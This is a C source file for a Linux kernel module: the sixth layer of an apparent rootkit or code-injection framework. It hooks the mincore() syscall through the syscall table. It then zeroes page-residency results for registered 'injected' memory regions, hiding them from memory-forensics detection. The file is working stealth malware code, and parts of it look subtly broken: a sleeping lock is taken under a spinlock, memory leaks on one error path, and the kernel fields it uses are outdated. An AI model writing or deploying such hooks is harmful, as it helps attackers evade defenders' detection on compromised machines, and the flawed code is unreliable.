// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: mincore() Residency Filtering
 * 
 * CRITICAL LAYER - mincore() reveals page residency and can detect
 * injected memory regions. Complete zeroing of residency for injected
 * pages required.
 */

#include <linux/kernel.h>
#include <linux/mm.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/sched.h>
#include <uapi/asm/unistd.h>
#include "singularity_core.h"

// ============================================================================
// mincore Residency Filtering
// ============================================================================

static sg_syscall_fn_t orig_mincore;

static asmlinkage long hooked_mincore(unsigned long a0, unsigned long a1,
				 unsigned long a2, unsigned long a3,
				 unsigned long a4, unsigned long a5)
{
	struct mc_range {
		unsigned long off;
		unsigned long len;
	};
	long rc;
	unsigned long start, len, end, nr_pages;
	unsigned char __user *vec;
	struct mc_range *ranges;
	size_t nr = 0, i;
	struct sg_entry *e;
	unsigned long irq_flags;
	struct mm_struct *mm;
	struct vm_area_struct *vma;
	bool vma_found;

	if (!orig_mincore)
		return -ENOSYS;

	rc = orig_mincore(a0, a1, a2, a3, a4, a5);
	if (rc != 0 ||
	    !sg_gate_entry(current->tgid, current->tgid, HK_FLAG_MINCORE))
		return rc;

	start = (unsigned long)a0;
	len = (unsigned long)a1;
	vec = (unsigned char __user *)a2;
	nr_pages = (len + PAGE_SIZE - 1) >> PAGE_SHIFT;
	end = start + (nr_pages << PAGE_SHIFT);

	ranges = kmalloc_array(SG_MAX_ENTRIES, sizeof(*ranges), GFP_KERNEL);
	if (!ranges)
		return rc;

	// Get target mm for VMA validation
	mm = get_task_mm(current);
	if (!mm)
		return rc;

	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		if (e->pid != current->tgid || !(e->flags & HK_FLAG_MINCORE) || e->size == 0)
			continue;

		// Validate against actual VMAs
		vma_found = false;
		sg_mmap_read_lock(mm);
		vma = mm->mmap;
		for (; vma; vma = vma->vm_next) {
			if (vma->vm_start >= e->base && vma->vm_end <= e->base + e->size) {
				vma_found = true;
				break;
			}
		}
		sg_mmap_read_unlock(mm);

		if (!vma_found)
			continue;

		unsigned long ov_s = max(start, e->base);
		unsigned long ov_e = min(end, e->base + e->size);
		if (ov_s < ov_e && nr < SG_MAX_ENTRIES) {
			ranges[nr].off = (ov_s - start) >> PAGE_SHIFT;
			ranges[nr].len = ((ov_e - ov_s) + PAGE_SIZE - 1) >> PAGE_SHIFT;
			nr++;
		}
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);
	mmput(mm);

	for (i = 0; i < nr; i++) {
		if (ranges[i].off + ranges[i].len <= nr_pages) {
			if (clear_user(vec + ranges[i].off, ranges[i].len))
				;
		}
	}
	if (nr > 0)
		sg_forensic_log(current->pid, "mincore", "zeroed_residency", (int)nr);

	kfree(ranges);
	return rc;
}

int l6_mincore_install(void)
{
	if (!g_syms.sys_call_table)
		return -ENOENT;
#ifdef __NR_mincore
	return sg_install_hook("l6_mincore", SG_HOOK_SYSCALL,
			       (void *)(long)__NR_mincore, hooked_mincore,
			       (void **)&orig_mincore);
#else
	return -ENOSYS;
#endif
}

void l6_mincore_uninstall(void)
{
	sg_uninstall_hook("l6_mincore");
}